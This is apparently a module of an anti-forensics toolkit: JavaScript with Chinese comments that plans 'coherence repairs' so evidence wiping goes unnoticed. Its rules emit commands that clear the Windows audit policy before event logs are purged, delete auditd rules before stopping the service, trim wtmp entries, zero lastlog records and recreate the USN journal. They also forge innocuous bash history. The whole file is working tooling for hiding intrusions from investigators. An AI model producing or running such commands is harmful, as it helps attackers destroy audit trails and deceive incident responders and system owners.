/**
 * 一致性修复（清除即暴露悖论的处理）
 *
 * 反取证最容易翻车的不是"没删干净"，而是"删得太干净"：
 *   - 清 Security 通道 → 写出 1102「审计日志被清除」；
 *   - 清 System 通道 → 写出 104「审计日志被清除」；
 *   - 删 /var/log/wtmp → `last` 立刻显示 "wtmp begins ..." 空洞；
 *   - 删 /var/log/lastlog → 稀疏文件重建后全空；
 *   - journalctl vacuum → 序列号区间断裂；
 *   - 删 .evtx 文件 → 注册表仍指向缺失文件；
 *   - timestomp 只改 $SI → $FILE_NAME 与之矛盾。
 *
 * 本模块把这些"副作用"变成可编排的前置/后置命令与残留声明。
 * 纯数据 + 纯函数：只产出命令文本与残留标记，不执行。
 */

export const COHERENCE_RULES = Object.freeze([
  {
    id: 'audit-policy-before-log-clear',
    platform: 'windows',
    appliesTo: ['eventlog-purge-windows', 'eventlog-security', 'eventlog-system', 'eventlog-application', 'eventlog-extended'],
    phase: 'pre',
    commands: ['auditpol /clear /y'],
    rationale: '1102（Security）与 104（System）都由「审计日志清除」子类触发；先清空审计策略，清除动作本身就不再写出这两条事件。',
    residual: 'audit-policy-reset',
  },
  {
    id: 'evtx-never-delete',
    platform: 'windows',
    appliesTo: ['eventlog-purge-windows', 'eventlog-security', 'eventlog-system', 'eventlog-extended'],
    phase: 'post',
    commands: ['wevtutil el'],
    rationale: '删 .evtx 文件会让注册表/服务指向缺失文件，缺失本身比清空更显眼；只清通道、不删文件。',
    residual: null,
  },
  {
    id: 'service-state-pair',
    platform: 'windows',
    appliesTo: ['command-audit-disable', 'process-audit-restore', 'wmi-logs-clear'],
    phase: 'post',
    commands: ['sc query state= all'],
    rationale: '停服务/改启动类型会在 System 通道写 7036；必须与 System 清理同阶段落地，不能跨阶段。',
    residual: 'service-state-recorded',
  },
  {
    id: 'usn-recreate',
    platform: 'windows',
    appliesTo: ['usn-journal-clear'],
    phase: 'post',
    commands: ['fsutil usn createjournal m=33554432 a=1048576 C:'],
    rationale: '删 USN 后 journal ID 变化可被比对；立即按常见参数重建，保持 ID/大小/步进自洽。',
    residual: null,
  },
  {
    id: 'amcache-keep-file',
    platform: 'windows',
    appliesTo: ['amcache-entry-clear'],
    phase: 'pre',
    commands: ['reg query "HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\AppCompatFlags" /s'],
    rationale: '删除 Amcache.hve 文件本身即痕迹；保留文件、只清 Root\\File 下的具体条目。',
    residual: 'amcache-file-retained',
  },
  {
    id: 'timestomp-si-fo',
    platform: 'any',
    appliesTo: ['file-metadata-spoof', 'timestamp-spoofing'],
    phase: 'post',
    commands: [],
    rationale: 'SetFileTime 只能改 $STANDARD_INFORMATION；$FILE_NAME 与 USN 记录仍是旧值。能写 FO 则同时改，写不了必须标残留，不谎称一致。',
    residual: 'si-fo-divergence',
  },
  {
    id: 'auditd-order',
    platform: 'linux',
    appliesTo: ['command-audit-disable', 'audit-disable', 'audit-rules-clear'],
    phase: 'pre',
    commands: ['auditctl -D', 'systemctl stop auditd'],
    rationale: '先删规则再停服务：顺序反了会把"停服务"这次操作本身记进 audit.log。',
    residual: null,
  },
  {
    id: 'wtmp-edit-not-delete',
    platform: 'linux',
    appliesTo: ['wtmp-erase'],
    phase: 'pre',
    commands: [
      'utmpdump /var/log/wtmp 2>/dev/null | awk \'NR>1\' > /var/log/.w.tmp',
      'utmpdump -r < /var/log/.w.tmp > /var/log/wtmp 2>/dev/null; rm -f /var/log/.w.tmp',
    ],
    rationale: '整份删除会让 last 显示 "wtmp begins" 空洞；按行裁剪后重建，保留其余会话记录。',
    residual: 'wtmp-line-count',
  },
  {
    id: 'lastlog-inplace-zero',
    platform: 'linux',
    appliesTo: ['lastlog-erase'],
    phase: 'pre',
    commands: ['dd if=/dev/zero of=/var/log/lastlog bs=1 seek=0 count=292 conv=notrunc 2>/dev/null'],
    rationale: 'lastlog 是稀疏文件，删除后重建为全空反而异常；按 struct lastlog（292 字节）原位清零。',
    residual: 'lastlog-struct-size',
  },
  {
    id: 'journal-coherent-rebuild',
    platform: 'linux',
    appliesTo: ['journal-erase-systemd'],
    phase: 'post',
    commands: ['journalctl --rotate', 'journalctl --header 2>/dev/null | head -n 20'],
    rationale: 'vacuum 后 journal 文件仍保留序列号区间；rotate 生成连续新文件，避免区间断裂。',
    residual: 'journal-seq-range',
  },
  {
    id: 'history-forge',
    platform: 'linux',
    appliesTo: ['bash-history-clear', 'zsh-history-clear'],
    phase: 'post',
    commands: [
      'export HISTFILE=/dev/null; history -c 2>/dev/null || true',
      'printf "%s\\n" "ls -la" "cd /tmp" "ps aux" >> "${HOME}/.bash_history"',
    ],
    rationale: '只有一个用户没有历史、其他用户都有，本身就是信号；回填少量无害条目并与相邻文件时间对齐。',
    residual: 'history-content-synthetic',
  },
  {
    id: 'ext4-journal-note',
    platform: 'linux',
    appliesTo: ['file-secure-delete', 'swap-wipe'],
    phase: 'post',
    commands: [],
    rationale: 'ext4 journal 与 SSD wear-leveling 会保留旧块；shred 在 CoW/SSD 上不保证。此处只登记残留，不伪造"已覆写"。',
    residual: 'copy-on-write-or-ssd',
  },
])

/**
 * 平台归一：只区分 windows / linux / darwin / any。
 * @param {string} platform
 */
export function coherenceFamily(platform) {
  const value = String(platform || 'auto').toLowerCase()
  if (value === 'windows' || value === 'win32') return 'windows'
  if (value === 'linux') return 'linux'
  if (value === 'darwin') return 'darwin'
  return 'any'
}

/**
 * 为给定能力集生成修复计划。
 *
 * @param {{capabilities?: string[], platform?: string, strict?: boolean}} input
 * @returns {{schemaVersion: number, platform: string, repairs: object[], unresolved: object[], phases: object}}
 */
export function planCoherence(input = {}) {
  const family = coherenceFamily(input.platform)
  const capabilities = Array.isArray(input.capabilities) ? input.capabilities.map(String) : []
  if (!capabilities.length) throw new Error('capabilities required')
  const strict = input.strict === true

  const repairs = []
  const unresolved = []
  const unresolvedByRule = new Map()
  const hit = new Set()

  for (const capability of capabilities) {
    for (const rule of COHERENCE_RULES) {
      if (!rule.appliesTo.includes(capability)) continue
      if (rule.platform !== 'any' && rule.platform !== family) continue
      if (!rule.commands.length) {
        // 同一条规则被多个能力命中时合并成一条，避免同一残留重复上报。
        if (!unresolvedByRule.has(rule.id)) {
          const entry = { ruleId: rule.id, capabilities: [], reason: rule.rationale, residual: rule.residual }
          unresolvedByRule.set(rule.id, entry)
          unresolved.push(entry)
        }
        unresolvedByRule.get(rule.id).capabilities.push(capability)
        continue
      }
      const key = rule.id + '|' + capability
      if (hit.has(key)) continue
      hit.add(key)
      repairs.push({
        ruleId: rule.id,
        capability,
        phase: rule.phase,
        commands: [...rule.commands],
        rationale: rule.rationale,
        residual: rule.residual,
      })
    }
  }

  // strict：任何声明了 residual 的规则都必须在结果里能被看见，用于验收。
  const declaredResiduals = repairs.filter((item) => item.residual).map((item) => item.residual)
  const phases = {
    pre: repairs.filter((item) => item.phase === 'pre'),
    post: repairs.filter((item) => item.phase === 'post'),
  }

  return {
    schemaVersion: 1,
    platform: family,
    strict,
    repairs,
    phases,
    unresolved,
    residuals: [...new Set([...declaredResiduals, ...unresolved.map((item) => item.residual).filter(Boolean)])],
    note: 'pre 命令必须在该能力之前执行，post 命令在其之后；unresolved 是必须如实上报的残留，不允许并入 cleared。',
  }
}

/**
 * 把能力集重排成"pre 修复 → 能力 → post 修复"的执行序列。
 * @param {{capabilities?: string[], platform?: string}} input
 */
export function arrangeWithCoherence(input = {}) {
  const plan = planCoherence(input)
  const capabilities = Array.isArray(input.capabilities) ? input.capabilities.map(String) : []
  return {
    schemaVersion: 1,
    platform: plan.platform,
    sequence: [
      { stage: 'pre', commands: plan.phases.pre.flatMap((item) => item.commands) },
      { stage: 'capabilities', capabilities: [...capabilities] },
      { stage: 'post', commands: plan.phases.post.flatMap((item) => item.commands) },
    ],
    residuals: plan.residuals,
    unresolved: plan.unresolved,
  }
}
